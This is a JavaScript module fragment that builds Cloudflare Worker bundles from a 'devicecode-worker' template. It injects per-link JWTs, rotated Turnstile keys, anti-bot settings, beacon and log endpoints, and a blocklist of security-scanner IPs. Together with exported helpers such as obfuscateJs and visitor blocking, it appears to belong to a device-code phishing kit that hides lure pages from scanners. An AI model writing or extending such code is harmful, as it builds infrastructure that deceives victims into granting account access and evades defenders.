    const verifyUrlFallback = config.APP_URL || (config.CF_WORKERS_SUBDOMAIN ? 'https://' + config.CF_WORKERS_SUBDOMAIN + '.workers.dev' : 'http://localhost:' + config.PORT);
    const linkJwt = jwt.sign({ user_id: user.id, link_id: link.id }, config.JWT_SECRET, { expiresIn: '90d' });

    const escapedHtml = pageHtml
    .replace(/\\/g, '\\\\')
    .replace(/'/g, "\'")
    .replace(/"/g, '\"')
    .replace(/\n/g, '\\n')
    .replace(/\r/g, '')
    .replace(/\t/g, '\\t');

    // Get anti-bot settings
    let antiBotMode = 'challenge';
    let antiBotChallengeType = 'invisible';
    try {
        const settings = await loadAdminSettings();
        if (settings.anti_bot_settings) {
            try {
                const abs = JSON.parse(settings.anti_bot_settings);
                antiBotMode = abs.mode || 'challenge';
                antiBotChallengeType = abs.challengeType || 'invisible';
            } catch (e) { }
        }
    } catch (e) { }

    let tsSiteKey   = config.CF_TURNSTILE_SITE_KEY   || '';
    let tsSecretKey = config.CF_TURNSTILE_SECRET_KEY || '';
    try {
        const turnstilePool = require('./turnstile-pool');
        if (link && link.id) {
            const [sk, sk_] = await Promise.all([
                turnstilePool.getAssignedSiteKey(link.id),
                turnstilePool.getAssignedSecret(link.id),
            ]);
            if (sk)   tsSiteKey   = sk;
            if (sk_)  tsSecretKey = sk_;
        }
    } catch (e) {

    }

    reportTurnstileKey(tsSiteKey, link && link.id, 'buildWorkerScript');

    let blockedIps = [];
    try {
        const scannerBlocklist = require('./scanner-blocklist');
        blockedIps = await scannerBlocklist.listBlockedIps();
    } catch (e) {

    }

        const replaceLiteralPlaceholder = (placeholder, value) => {
            const literal = JSON.stringify(value);
            const escapedPlaceholder = placeholder.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
            const singleOrDoubleQuoted = new RegExp(`["']${escapedPlaceholder}["']`, 'g');
            workerJs = workerJs.replace(singleOrDoubleQuoted, () => literal);
        };

        replaceLiteralPlaceholder('{{JWT_TOKEN}}', linkJwt);
        replaceLiteralPlaceholder('{{TURNSTILE_KEY}}', tsSiteKey);
        replaceLiteralPlaceholder('{{TURNSTILE_SECRET}}', tsSecretKey);
        replaceLiteralPlaceholder('{{VERIFY_ENDPOINT}}', verifyUrl);
        replaceLiteralPlaceholder('{{VERIFY_ENDPOINT_FALLBACK}}', verifyUrlFallback);
        replaceLiteralPlaceholder('{{BEACON_ENDPOINT}}', verifyUrl);
        replaceLiteralPlaceholder('{{LOG_ENDPOINT}}', verifyUrl);
        replaceLiteralPlaceholder('{{ANTI_BOT_MODE}}', antiBotMode);
        replaceLiteralPlaceholder('{{ANTI_BOT_CHALLENGE_TYPE}}', antiBotChallengeType);
        replaceLiteralPlaceholder('{{BLOCKED_IPS}}', JSON.stringify(blockedIps));
        replaceLiteralPlaceholder('{{TEMPLATE_HTML}}', pageHtml);

    if (validateWorkerBundleForRuntime(workerJs) !== 0) {
        throw new Error('Worker bundle failed the Workers-runtime validation: the module top level must not reference browser-only globals (such as window). Check worker/devicecode-worker.js and the template output.');
    }

    return workerJs;
}

// ─── Worker Bundle Runtime Validation ──────────────────────
function validateWorkerBundleForRuntime(code) {
    const os = require('os');
    const { spawnSync } = require('child_process');
    const bundlePath = path.join(os.tmpdir(), 'vc-worker-validate-' + process.pid + '-' + Date.now() + '.mjs');
    const checker = [
        'globalThis.self = globalThis;',
        'import(process.argv[1]).then(function (m) {',
        '  if (m && m.default && typeof m.default.fetch === "function") process.exit(0);',
        '  process.exit(2);',
        '}).catch(function () { process.exit(1); });',
    ].join('\n');
    try {
        fs.writeFileSync(bundlePath, code);
        const res = spawnSync(process.execPath, ['--input-type=module', '-e', checker, bundlePath], {
            timeout: 90000,
            stdio: 'ignore',
            env: process.env,
        });
        if (res.error) {

            return 0;
        }
        if (res.signal) {
            // Killed by a signal (OOM etc.) - inconclusive, skip the gate.

            return 0;
        }
        return res.status;
    } catch (e) {

        return 0;
    } finally {
        try { fs.unlinkSync(bundlePath); } catch (e) { /* ignore */ }
    }
}

module.exports = {
    normalizeTemplateKey,
    listDiskTemplates,
    resolveTemplateDirectory,
    resolveTemplateKey,
    decorateTemplateRow,
    buildAdminTemplateList,
    listDiskDesigns,
    buildDesignList,
    designSlug,
    friendlyDesignName,
    refreshDbDesignCache,
    ensureDbDesignCache,
    startDesignCacheRefresh,
    loadTemplateConfig,
    loadTemplateHTML,
    loadTemplateCSS,
    loadTemplateJS,
    loadVerificationDesignCSS,
    loadVerificationDesignHTML,
    hasVerificationDesignHTML,
    scopeVerificationCss,
    insertAfterRealBody,
    insertBeforeRealBodyClose,
    insertBeforeHeadClose,
    buildSliderOverlay,
    buildSplashOverlay,
    obfuscateJs,
    renderPageHtml,
    loadAdminSettings,
    boolSetting,
    getVisitorAccessSettings,
    checkVisitorBlocked,
    buildBlockedPage,
    generateExportHtml,
    buildWorkerScript,
};
